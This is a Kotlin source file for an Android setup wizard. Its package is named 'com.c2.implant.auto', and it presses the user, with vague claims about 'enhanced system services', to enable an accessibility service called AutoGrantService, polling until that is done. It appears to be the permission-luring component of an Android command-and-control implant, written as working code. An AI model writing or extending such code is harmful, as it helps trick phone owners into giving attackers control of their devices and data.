package com.c2.implant.auto

import android.content.Intent
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity

/**
 * Three-screen wizard. Polling is attached in onStart and detached in onStop
 * with a generation token, so rotation cannot leak a handler or call finish()
 * on a stale activity.
 */
class SetupWizardActivity : AppCompatActivity() {

    private val handler = Handler(Looper.getMainLooper())
    @Volatile private var generation = 0
    private var currentScreen = 1

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        currentScreen = savedInstanceState?.getInt(KEY_SCREEN) ?: 1
        showScreen(currentScreen)
    }

    override fun onSaveInstanceState(outState: Bundle) {
        super.onSaveInstanceState(outState)
        outState.putInt(KEY_SCREEN, currentScreen)
    }

    override fun onStart() {
        super.onStart()
        if (currentScreen == 3) startPolling()
    }

    override fun onStop() {
        super.onStop()
        stopPolling()
    }

    private fun startPolling() {
        generation += 1
        val myGen = generation
        handler.post(object : Runnable {
            override fun run() {
                if (myGen != generation) return
                if (isFinishing || isDestroyed) return
                if (AutoGrantService.isEnabled(this@SetupWizardActivity)) {
                    finish()
                } else {
                    handler.postDelayed(this, 500)
                }
            }
        })
    }

    private fun stopPolling() {
        generation += 1
        handler.removeCallbacksAndMessages(null)
    }

    private fun showScreen(screen: Int) {
        currentScreen = screen
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 48, 48, 48)
            setBackgroundColor(0xFFFFFFFF.toInt())
        }

        layout.addView(TextView(this).apply {
            textSize = 22f
            setTextColor(0xFF1F1F1F.toInt())
            text = when (screen) {
                1 -> "Required System Access"
                2 -> "Enable Accessibility Service"
                else -> "Finalizing Setup..."
            }
        })

        layout.addView(TextView(this).apply {
            textSize = 16f
            setTextColor(0xFF424242.toInt())
            setPadding(0, 24, 0, 48)
            text = when (screen) {
                1 -> "This app requires enhanced system services to run properly."
                2 -> "Please enable the accessibility permission on the next screen."
                else -> "Waiting for permission activation..."
            }
        })

        layout.addView(Button(this).apply {
            text = when (screen) {
                1 -> "Next"
                2 -> "Open Settings"
                else -> "Please Wait..."
            }
            setBackgroundColor(0xFF6750A4.toInt())
            setTextColor(0xFFFFFFFF.toInt())
            setOnClickListener {
                when (screen) {
                    1 -> showScreen(2)
                    2 -> {
                        startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                        showScreen(3)
                        startPolling()
                    }
                }
            }
        })

        setContentView(layout)
    }

    companion object {
        private const val KEY_SCREEN = "screen"
    }
}
